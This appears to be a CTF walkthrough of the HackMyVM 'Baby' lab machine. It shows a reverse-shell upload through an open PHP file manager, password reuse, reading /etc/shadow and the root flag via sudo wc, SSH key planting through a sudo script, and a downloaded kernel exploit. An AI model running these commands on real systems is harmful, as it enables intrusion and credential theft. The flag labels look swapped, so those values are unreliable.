+++
title = "Baby - Walkthrough"
date = "2026-11-21"
author = "nvru"
description = "Walkthrough for the Baby machine (Easy Linux)."
tags = [
  "ctf",
  "walkthrough",
  "linux",
  "apache",
  "php-filemanager",
  "file-upload",
  "reverse-shell",
  "sudo",
  "ssh-key",
  "cve",
  "privilege-escalation",
  "easy"
]
draft = false
+++

## Overview

- **Platform**: `HackMyVm`
- **Difficulty:** `Easy`
- **OS**: `Linux`
- **Attacker IP:** `10.0.0.2`
- **Target Machine IP:** `10.0.0.4`

The objective was to enumerate the target, identify the exposed services, gain initial access by uploading a PHP reverse shell through a publicly accessible file manager, and escalate privileges by abusing permissive `sudo` rules configured for several local users.

---

## Port Scanning

### Hosts Entry

I added the machine name to `/etc/hosts`:

```bash
echo "10.0.0.4 baby.hmv" | sudo tee -a /etc/hosts
```

### RustScan

```bash
rustscan -a 10.0.0.4 -b 500 -- -sC -sV -A -oN nmap/init
```

### Results

```text
PORT   STATE SERVICE REASON  VERSION
22/tcp open  ssh     syn-ack OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey:
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDRmicDuAIhDTuUUa37WCIEK2z2F1aDUtiJpok20zMzkbe1B41ZvvydX3JHjf7mgl0F/HRQlGHiA23Il+dwr0YbbBa2ggd5gDl95RSHhuUff/DIC10OFbP3YU8A4ItFb8pR6dN8jr+zU1SZvfx6FWApSkTJmeLPq9PN889+ibvckJcOMqrm1Y05FW2VCWn8QRvwivnuW7iU51IVz7arFe8JShXOLu0ANNqZEXyJyWjaK+MqyOK6ZtoWdyinEQFua81+tBZuvS+qb+AG15/h5hBsS/tUgVk5SieY6cCRvkYFHB099e1ggrigfnN4Kq2GvzRUYkegjkPzJFQ7BhPyxT/kDKrlVcLX54sXrp0poU5R9SqSnnESXVM4HQfjIIjTrJFufc2nBF+4f8dH3qtQ+jJkcPEKNVSKKEDULEk1BSBdokhh1GidxQY7ok+hEb9/wPmo6RBeb1d5t11SP8R5UHyI/yucRpS2M8hpBaovJv8pX1VwpOz3tUDJWCpkB3K8HDk=
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBI2Hl4ZEYgnoDQflo03hI6346mXex6OPxHEjxDufHbkQZVosDPFwZttA8gloBLYLtvDVo9LZZwtv7F/EIiQoIHE=
|   256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILRLvZKpSJkETalR4sqzJOh8a4ivZ8wGt1HfdV3OMNY1
80/tcp open  http    syn-ack Apache httpd 2.4.62 ((Debian))
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Apache/2.4.62 (Debian)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Only two services were exposed:

- **22** - SSH
- **80** - Apache HTTP Server

The web application became the primary attack surface.

---

## Enumeration

### HTTP Enumeration

Browsing to `http://baby.hmv` opened a simple file manager with no authentication. The page footer identified it as **simple php filemanager** by `jcampbell1`.

![HTTP file manager](/images/hmv/baby/http.png)

Checking the page source revealed a GitHub link pointing to the project author:

```text
https://github.com/jcampbell1
```

![GitHub link](/images/hmv/baby/github_page.png)

The account had no public repositories, so the link did not lead directly to an exploit. The important detail was that the web server was running a writable PHP file manager.

---

## Initial Access

### PHP File Upload

Since the file manager allowed arbitrary files to be uploaded, I created a PHP reverse shell pointing back to my machine and uploaded it as `rev.php`.

![Uploaded reverse shell](/images/hmv/baby/upload_rev.png)

With a listener running, I requested the uploaded file directly:

```bash
nc -lvnp 4444
```

```text
http://baby.hmv/rev.php
```

![Reverse shell URL](/images/hmv/baby/upload_rev_url.png)

The listener received a shell as **www-data**.

---

## Privilege Escalation

### www-data Enumeration

I started by checking which users existed on the machine.

```bash
cat /etc/passwd | grep sh$
```

```text
root:x:0:0:root:/root:/bin/bash
welcome:x:1000:1000:,,,:/home/welcome:/bin/bash
aaa:x:1001:1001:pa**wd -> root:/home/aaa:/bin/bash
bbb:x:1002:1002:,,,:/home/bbb:/bin/bash
ccc:x:1003:1003:,,,:/home/ccc:/bin/bash
```

![Users](/images/hmv/baby/etc_passwd.png)

The GECOS field for `aaa` contained the hint:

```text
pa**wd -> root
```

This suggested that the password for `aaa` was `root`, and that the same password might work for the other users.

Checking `/home` showed three user directories, but none were accessible as `www-data`.

![Home directories](/images/hmv/baby/homes.png)

---

### www-data → aaa

Using the password from the hint, I switched to `aaa`.

```bash
su aaa
# password: root
```

```bash
whoami
```

```text
aaa
```

![su aaa](/images/hmv/baby/su_aaa.png)

Checking sudo permissions revealed that `aaa` could run `wc` as root.

```bash
sudo -l
```

```text
User aaa may run the following commands on Baby:
    (ALL) NOPASSWD: /usr/bin/wc
```

![sudo aaa](/images/hmv/baby/sudo_aaa.png)

Because `wc` prints the contents of the file it reads, it can be used as a file reader when executed through sudo. I used it to dump `/etc/shadow` and the root flag.

```bash
sudo wc -l /etc/shadow
sudo -u root wc --files0-from /etc/shadow
sudo -u root wc --files0-from /root/root.txt
```

The last command treated the flag as a filename and leaked it in the error message. Reading `/root/root.txt` directly with `cat` failed, as expected, because the file is root-only.

![Root flag as aaa](/images/hmv/baby/aaa_root_flag.png)

---

### www-data → bbb

The same password also worked for `bbb`.

```bash
su bbb
# password: root
```

![su bbb](/images/hmv/baby/su_bbb.png)

The sudo configuration for `bbb` allowed `ls`:

```text
User bbb may run the following commands on Baby:
    (ALL) NOPASSWD: /usr/bin/ls
```

![sudo bbb](/images/hmv/baby/sudo_bbb.png)

While `ls` is not a direct file reader, running it as root allowed me to list the contents of root's home directory and SSH directory.

```bash
sudo -u root ls -la /root/
sudo -u root ls -la /root/.ssh/
```

![Root directory](/images/hmv/baby/slash_root.png)

The `/root/.ssh/` directory was empty, so there was no private key to use.

![Root SSH directory](/images/hmv/baby/slash_root_ssh.png)

---

### www-data → ccc

The password `root` worked for `ccc` as well.

```bash
su ccc
# password: root
```

![su ccc](/images/hmv/baby/su_ccc.png)

The sudo rule for `ccc` allowed a custom script:

```text
User ccc may run the following commands on Baby:
    (ALL) NOPASSWD: /opt/ccc.sh
```

![sudo ccc](/images/hmv/baby/sudo_ccc.png)

The script was owned by `root` with mode `0700`, so `ccc` could not read it.

```bash
cat /opt/ccc.sh
# cat: /opt/ccc.sh: Permission denied
ls -la /opt/ccc.sh
# -rwx------ 1 root root 69 Oct 12  2025 /opt/ccc.sh
```

![ccc.sh permissions](/images/hmv/baby/ccc.sh.png)

Running it produced a useful error.

```bash
sudo -u root /opt/ccc.sh
```

```text
cp: cannot stat '/home/ccc/.ssh/id_rsa.pub': No such file or directory
```

![ccc.sh error](/images/hmv/baby/sudo_cc_error.png)

The error revealed that the script copied `ccc`'s public SSH key somewhere, most likely into root's `authorized_keys`. I generated a key pair for `ccc` and ran the script again.

```bash
ssh-keygen
```

![Generate SSH key](/images/hmv/baby/ccc_gen_ssh.png)

```bash
sudo -u root /opt/ccc.sh
ssh root@localhost -i .ssh/id_rsa
```

The public key had been installed for root, so SSH authentication succeeded and provided a root shell.

![ccc to root](/images/hmv/baby/ccc_to_root.png)

![Root shell](/images/hmv/baby/root.png)

---

### welcome Account

The `welcome` account had a password that was recovered through brute forcing:

```text
welcome:todd
```

![SSH as welcome](/images/hmv/baby/ssh_welcome.png)

However, the account had no sudo permissions and no home directory.

```bash
sudo -l
cd
```

```text
Sorry, user welcome may not run sudo on Baby.
-bash: cd: /home/welcome: No such file or directory
```

![welcome has nothing](/images/hmv/baby/welcome_to_nothing.png)

---

## CVE Checks

### Pack2TheRoot

LinPEAS flagged PackageKit as vulnerable to **CVE-2026-41651 (Pack2TheRoot)**.

![LinPEAS Pack2TheRoot](/images/hmv/baby/linpeas_pack2root.png)

I tried the public exploit, but the race condition failed on this system.

![Pack2TheRoot failed](/images/hmv/baby/pack2root_failed.png)

### copy-fail-c

Since the machine had `gcc` and `make`, I also tested the **copy-fail-c** exploit.

```bash
wget https://github.com/tgies/copy-fail-c/archive/refs/heads/main.zip
unzip main.zip
cd copy-fail-c-main
make
./exploit-passwd noLibc/ payload vulnerable
```

The exploit succeeded and produced a root shell, which was used to read `/root/root.txt` directly.

![copy-fail-c](/images/hmv/baby/copy_fail.png)

This was an alternative path to the same result; the intended route was through the `sudo` misconfigurations.

---

## Credentials

```text
aaa:root
bbb:root
ccc:root
welcome:todd
```

---

## Flags

```text
user:flag{root-7ed9295c3bdb1aaf2b427b64942b40fb}
root:flag{user-b8694d827c0f13f22ed3bc610c19ec15}
```
